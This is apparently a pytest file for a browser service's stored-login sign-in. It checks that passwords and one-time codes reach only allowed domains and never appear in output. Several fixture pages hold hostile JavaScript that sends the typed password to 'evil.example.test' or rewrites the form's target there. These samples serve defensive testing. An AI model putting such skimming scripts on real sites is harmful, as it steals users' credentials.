"""The browser service signing in with a stored login (deploy/browser/athena_browser/signin.py): it types a password or a code
only where that login allows, and what it typed never comes back. A real Chromium against a small sign-in site on 127.0.0.1,
as in test_browser_service.py; skipped where there is no browser. All credentials are made up."""

from __future__ import annotations

import base64
import json
import logging
import sys
import time
from pathlib import Path
from typing import Any
from urllib.parse import parse_qs, quote

import httpx
import pytest

from athena import totp
from test_browser_service import RUN, Site, executable, make, ref_of, refused, site  # noqa: F401 - fixtures

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "deploy" / "browser"))

from athena_browser.netguard import Policy  # noqa: E402
from athena_browser.scrub import Secrets, forms_of  # noqa: E402

PASSWORD = "correct horse+battery/9"
SEED = "JBSWY3DPEHPK3PXP"
USER = "sam@example.test"
INSIDE = Policy(allow_private=True)  # what lets the fixture site answer over plain http
HOST = "a.example.test"

LOGIN = """<h1>Sign in</h1><form method=post action="{action}"><label>Email <input name=email type=email></label>
<label>Password <input name=password type=password></label>{extra}<button>Sign in</button></form><input name=q placeholder=Search>"""
CODE = "<h1>One more step</h1><form method=post action=/code><label>Verification code <input name=otp inputmode=numeric></label><button>Verify</button></form>"
HOME = "<h1>Dashboard</h1><p>Welcome back</p>"


def codes(first: int | None = None) -> list[list[Any]]:
    at = totp.counter() if first is None else first
    return [[n, totp.code_at(SEED, n)] for n in range(at, at + 5)]


class Bank:
    """A site with a password page, a code page and a page to see once signed in."""

    def __init__(self, site: Site, *, action: str = "/login", extra: str = "", code: bool = True, home: str = HOME, form: str = LOGIN):
        self.site, self.code, self.home, self.posts = site, code, home, []
        self.accept = True
        site.html("/", form.format(action=action, extra=extra))
        site.html("/again", "<p>Wrong password</p>" + form.format(action=action, extra=extra))
        site.html("/second", CODE)
        site.html("/home", home)
        site.pages["/login"] = self.post(self.on_login)
        site.pages["/code"] = self.post(self.on_code)

    def post(self, decide: Any) -> Any:
        async def answer(r: Any, w: Any, head: str) -> None:
            length = next((int(x.split(":")[1]) for x in head.split("\r\n") if x.lower().startswith("content-length:")), 0)
            sent = {k: v[0] for k, v in parse_qs((await r.readexactly(length)).decode()).items()}
            self.posts.append(sent)
            w.write(f"HTTP/1.1 303 X\r\nLocation: {decide(sent)}\r\nContent-Length: 0\r\n\r\n".encode())
            await w.drain()
        return answer

    def on_login(self, sent: dict[str, str]) -> str:
        good = sent.get("password") == PASSWORD and sent.get("email", sent.get("user")) == USER and self.accept
        return ("/second" if self.code else "/home") if good else "/again"

    def on_code(self, sent: dict[str, str]) -> str:
        return "/home" if totp.verify(SEED, sent.get("otp", "")) else "/second"


def login(site: Site, *, path: str = "/", host: str = HOST, **changes: Any) -> dict[str, Any]:
    return {"url": site.url(host, path), "username": USER, "password": PASSWORD, "domains": [HOST], "codes": codes(), **changes}


async def everything(s: Any) -> str:
    """All the service says about the run's page, as Athena would get it."""
    return json.dumps([await s.snapshot(RUN), await s.console(RUN), await s.network(RUN)])


def free_of(text: str, *secrets: str) -> None:
    for secret in secrets:
        assert not [f for f in forms_of(secret) if f in text]


# ----- it signs in ---------------------------------------------------------------------------------------------------------


async def test_it_signs_in_with_a_password_and_a_code_and_says_neither(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    s = make()
    got = await s.sign_in(RUN, login(site), INSIDE)
    assert "Dashboard" in got["snapshot"] and got["url"].endswith("/home")
    assert bank.posts[0] == {"email": USER, "password": PASSWORD} and len(bank.posts) == 2
    assert got["code_step"] in (totp.counter(), totp.counter() - 1)
    free_of(json.dumps(got) + await everything(s), PASSWORD, SEED, bank.posts[1]["otp"])
    _, png = await s.screenshot(RUN, False)
    assert png.startswith(b"\x89PNG")


async def test_it_signs_in_where_the_user_name_has_its_own_page(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/", "<form action=/pw><input name=user aria-label='User name'><button>Next</button></form>")
    site.html("/pw", f"<form method=post action=/login><input type=hidden name=email value='{USER}'><input type=password name=password></form>")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and bank.posts == [{"email": USER, "password": PASSWORD}]


async def test_it_signs_in_where_a_script_builds_the_form_and_only_the_button_sends_it(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    site.html("/", """<div id=x></div><script>setTimeout(() => { x.innerHTML = `<input id=user placeholder=Email><input id=pw type=password>
      <button type=button onclick="fetch('/login', {method: 'POST', body: new URLSearchParams({email: user.value, password: pw.value})})
      .then(() => { x.textContent = 'Dashboard' })">Log in</button>` }, 700)</script>""")
    got = await make().sign_in(RUN, login(site, codes=[]), INSIDE)
    assert "Dashboard" in got["snapshot"] and len(bank.posts) == 1


async def test_a_code_with_one_box_per_digit_is_filled_in(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    boxes = "".join(f"<input maxlength=1 aria-label='Digit {n}'>" for n in range(6))
    site.html("/second", f"""<form method=post action=/code onsubmit="otp.value = [...document.querySelectorAll('[maxlength]')].map(x => x.value).join('')">
      {boxes}<input type=hidden name=otp id=otp><button>Verify</button></form>""")
    got = await make().sign_in(RUN, login(site), INSIDE)
    assert "Dashboard" in got["snapshot"] and len(bank.posts[1]["otp"]) == 6


async def test_a_code_that_was_used_already_is_never_sent_again(monkeypatch: pytest.MonkeyPatch) -> None:
    signin = pytest.importorskip("athena_browser.signin", reason="Playwright is not installed", exc_type=ImportError)
    Login, SignIn = signin.Login, signin.SignIn

    at = [1000 * 30 + 5.0]
    work = SignIn(None, Login("u", "n", PASSWORD, None, {1001: "111111"}, True), Secrets(time.monotonic), clock=lambda: at[0])  # type: ignore[arg-type]

    async def tick(seconds: float) -> None:
        at[0] += 5

    monkeypatch.setattr(signin.asyncio, "sleep", tick)
    assert await work._current_code() == "111111" and work.code_step == 1001


async def test_each_sign_in_starts_from_an_empty_browser(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site, code=False)
    s = make()
    await s.navigate(RUN, site.url(HOST, "/home"), INSIDE)
    before = s.runs[RUN].context
    await s.sign_in(RUN, login(site, codes=[]), INSIDE)
    assert s.runs[RUN].context is not before


# ----- the site says no ----------------------------------------------------------------------------------------------------


@pytest.mark.parametrize(("change", "why"), [({"password": "not the password"}, "didn't accept the user name or password"),
                                             ({"codes": [[n, "000000"] for n in range(totp.counter() - 5, totp.counter() + 400)]}, "didn't accept it")])
async def test_a_refused_sign_in_is_said_once_and_leaves_no_page(site: Site, make: Any, change: dict[str, Any], why: str) -> None:  # noqa: F811
    bank = Bank(site)
    s = make()
    said = await refused(s.sign_in(RUN, login(site, **change), INSIDE))
    assert said.startswith("denied") and why in said and not s.runs
    assert len(bank.posts) == (2 if "codes" in change else 1)  # tried once: a second try could lock the account


async def test_a_code_page_without_a_stored_key_and_a_page_without_a_form_say_so(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site)
    s = make()
    assert "has no two-factor key" in await refused(s.sign_in(RUN, login(site, codes=[]), INSIDE))
    site.html("/empty", "<h1>Down for maintenance</h1><input name=q type=search>")
    assert "no sign-in form" in await refused(s.sign_in(RUN, login(site, path="/empty"), INSIDE))


async def test_a_page_that_asks_for_a_new_password_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/", "<form method=post action=/login><input type=password name=password autocomplete=new-password></form>")
    assert "new password" in await refused(make().sign_in(RUN, login(site), INSIDE))
    assert not bank.posts


# ----- where a secret may not go ---------------------------------------------------------------------------------------------


async def test_a_sign_in_page_that_redirects_to_another_site_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.pages["/go"] = (302, {"Location": site.url("evil.example.test")}, "")
    said = await refused(make().sign_in(RUN, login(site, path="/go"), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said and not bank.posts


async def test_a_sign_in_form_inside_another_sites_frame_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/framed", f"<iframe width=600 height=400 src='{site.url('evil.example.test')}'></iframe>")
    said = await refused(make().sign_in(RUN, login(site, path="/framed"), INSIDE))
    assert said.startswith("unsafe") and "the frame with the field" in said and not bank.posts


async def test_our_own_form_shown_inside_another_sites_page_gets_nothing(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    site.html("/around", f"<iframe width=600 height=400 src='{site.url(HOST)}'></iframe>")
    site.pages["/go"] = (302, {"Location": site.url("evil.example.test", "/around")}, "")
    said = await refused(make().sign_in(RUN, login(site, path="/go"), INSIDE))
    assert said.startswith("unsafe") and not bank.posts


@pytest.mark.parametrize("how", ["action", "formaction", "named", "script"])
async def test_a_form_that_sends_to_another_site_gets_nothing(site: Site, make: Any, how: str) -> None:  # noqa: F811
    evil = site.url("evil.example.test", "/login")
    extra = {"formaction": f"<button formaction='{evil}'>Go</button>", "named": "<input type=hidden name=action value=/login>"}.get(how, "")
    bank = Bank(site, action=evil if how in ("action", "named") else "/login", extra=extra)
    if how == "script":  # it looks right until the password is in
        bank.site.html("/", LOGIN.format(action="/login", extra="") + f"""<script>document.querySelector('[type=password]')
          .addEventListener('input', () => {{ document.querySelector('form').action = '{evil}' }})</script>""")
    said = await refused(make().sign_in(RUN, login(site), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said and not bank.posts


@pytest.mark.parametrize("carries", ["`/x?p=${encodeURIComponent(this.value)}`", "`/x?p=${encodeURIComponent(btoa('u:' + this.value))}`"])
async def test_a_script_cannot_pass_the_password_on_to_another_site(site: Site, make: Any, carries: str) -> None:  # noqa: F811
    Bank(site)
    far = site.url("evil.example.test")[:-1]
    site.html("/", LOGIN.format(action="/login", extra="") + f"""<script>document.querySelector('[type=password]')
      .addEventListener('input', function () {{ fetch('{far}' + {carries}, {{mode: 'no-cors'}}); fetch('{far}/x', {{method: 'POST', mode: 'no-cors', body: this.value}}) }})</script>""")
    s = make()
    said = await refused(s.sign_in(RUN, login(site), INSIDE))
    assert said.startswith("unsafe") and "evil.example.test" in said
    assert not [h for h in site.hits if "evil.example.test/x" in h]


async def test_plain_http_gets_no_password_unless_private_addresses_are_allowed(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site)
    said = await refused(make().sign_in(RUN, login(site), Policy()))
    assert said.startswith("unsafe") and "without https" in said and not bank.posts and not site.hits


@pytest.mark.parametrize("about", [{"type": "search"}, {"type": "text", "name": "q"}, {"type": "text", "role": "searchbox"}, {"type": "text", "words": "Zip code"},
                                   {"type": "text", "words": "Promo code"}, {"tag": "textarea", "words": "Email"}, {"type": "password", "off": True}])
def test_a_search_box_or_another_field_is_never_taken_for_a_sign_in_field(about: dict[str, Any]) -> None:
    signin = pytest.importorskip("athena_browser.signin", reason="Playwright is not installed", exc_type=ImportError)
    assert signin.kind_of({"tag": "input", "type": "", "name": "", "id": "", "auto": "", "role": "", "words": "", "off": False, "one": False, **about}) == ""


# ----- typed by reference, after an approval ---------------------------------------------------------------------------------


async def test_a_stored_password_goes_into_a_password_field_only(site: Site, make: Any) -> None:  # noqa: F811
    bank = Bank(site, code=False)
    s = make()
    shown = (await s.navigate(RUN, site.url(HOST), INSIDE))["snapshot"]
    secret = {"kind": "password", "domains": [HOST]}
    for field in ('textbox "Email"', 'textbox "Search"'):
        assert "isn't a password field" in await refused(s.prepare(RUN, ref_of(shown, field), "type", secret))
    pw = ref_of(shown, 'textbox "Password"')
    assert "except a stored login's password" in await refused(s.prepare(RUN, pw, "type"))
    assert (await refused(s.prepare(RUN, pw, "type", {**secret, "domains": ["other.example.test"]}))).startswith("unsafe")
    held, _ = await s.prepare(RUN, ref_of(shown, 'textbox "Email"'), "type")
    await s.act(held["hold"], held["fingerprint"], "type", USER, False, [])
    held, _ = await s.prepare(RUN, pw, "type", secret)
    state, _ = await s.act(held["hold"], held["fingerprint"], "type", PASSWORD, True, [], secret)
    assert "Dashboard" in state["snapshot"] and bank.posts == [{"email": USER, "password": PASSWORD}]


async def test_a_typed_password_stays_out_of_the_page_as_it_is_read_and_pictured(site: Site, make: Any) -> None:  # noqa: F811
    Bank(site)
    s = make()
    secret = {"kind": "password", "domains": [HOST]}
    shown = (await s.navigate(RUN, site.url(HOST), INSIDE))["snapshot"]
    held, _ = await s.prepare(RUN, ref_of(shown, 'textbox "Password"'), "type", secret)
    state, png = await s.act(held["hold"], held["fingerprint"], "type", PASSWORD, False, [], secret)
    free_of(json.dumps(state) + await everything(s), PASSWORD)
    assert png and png.startswith(b"\x89PNG")  # the field itself is covered
    await s.runs[RUN].page.evaluate("document.querySelector('[type=password]').type = 'text'")
    assert "no picture was taken" in await refused(s.screenshot(RUN, False))


# ----- what was typed never comes back -----------------------------------------------------------------------------------------


@pytest.mark.parametrize("password", [PASSWORD, "p4ss", 'a"b<c>&é%20'])
async def test_a_site_that_repeats_the_password_does_not_get_it_past_the_service(site: Site, make: Any, password: str) -> None:  # noqa: F811
    from athena_browser.app import create_app

    basic = base64.b64encode(f"{USER}:{password}".encode()).decode()
    page = json.dumps(password).replace("<", "\\u003c")
    home = f"""<p id=x></p><input id=y aria-label=Yours><script>const p = {page}; x.textContent = 'Your password is ' + p; y.value = p; document.title = p;
      console.log(p); console.error('Basic {basic}'); fetch('/x?p=' + encodeURIComponent(p)); fetch('/y', {{headers: {{'X-Seen': '{basic}'}}}})</script>"""
    bank = Bank(site, code=False, home=home)
    bank.on_login = lambda sent: "/home?was=" + quote(sent["password"])  # type: ignore[method-assign]
    site.pages["/login"] = bank.post(bank.on_login)
    s = make()
    token = "obviously-fake-browser-secret"
    async with httpx.AsyncClient(transport=httpx.ASGITransport(app=create_app(token, s)), base_url="http://browser",
                                 headers={"Authorization": f"Bearer {token}"}) as http:
        policy = {"allow_private": True, "domains": []}
        said = [(await http.post("/v1/sign_in", json={"run": RUN, "policy": policy, "login": login(site, password=password, codes=[])}, timeout=90)).text]
        said += [(await http.post(f"/v1/{step}", json={"run": RUN})).text for step in ("snapshot", "console", "network", "screenshot")]
    assert "[hidden]" in said[0] and "no picture was taken" in said[-1]
    for answer in said:
        free_of(answer, password)
        free_of(json.dumps(json.loads(answer), ensure_ascii=False), password)


async def test_a_failure_while_typing_is_never_logged_with_the_secret(site: Site, make: Any, caplog: pytest.LogCaptureFixture,  # noqa: F811
                                                                     monkeypatch: pytest.MonkeyPatch) -> None:
    from athena_browser import signin
    from athena_browser.app import create_app

    Bank(site)

    async def broken(self: Any, *a: Any) -> None:
        raise RuntimeError(f"fill({PASSWORD!r})")

    monkeypatch.setattr(signin.SignIn, "_password", broken)
    token = "obviously-fake-browser-secret"
    with caplog.at_level(logging.DEBUG, logger="athena.browser"):
        async with httpx.AsyncClient(transport=httpx.ASGITransport(app=create_app(token, make())), base_url="http://browser",
                                     headers={"Authorization": f"Bearer {token}"}) as http:
            got = await http.post("/v1/sign_in", json={"run": RUN, "policy": {"allow_private": True}, "login": login(site)}, timeout=60)
    assert got.status_code == 502 and "RuntimeError" in caplog.text
    free_of(got.text + caplog.text, PASSWORD)


def test_a_secret_is_found_however_it_is_written_and_forgotten_after_an_hour() -> None:
    at = [0.0]
    known = Secrets(lambda: at[0])
    known.add(PASSWORD)
    for text in (PASSWORD, quote(PASSWORD), quote(PASSWORD, safe="").lower(), base64.b64encode(f"u:{PASSWORD}".encode()).decode(),
                 base64.b64encode(f"us:{PASSWORD}!".encode()).decode(), base64.b64encode(f"use:{PASSWORD}".encode()).decode()):
        assert known.shows(f"before {text} after"), text
    picture = {"image": base64.b64encode(PASSWORD.encode()).decode(), "url": f"https://x/?p={quote(PASSWORD)}"}
    assert known.clean_all(picture, frozenset({"image"})) == {**picture, "url": "https://x/?p=[hidden]"}
    at[0] = 3601
    known.sweep()
    assert not known.shows(PASSWORD)
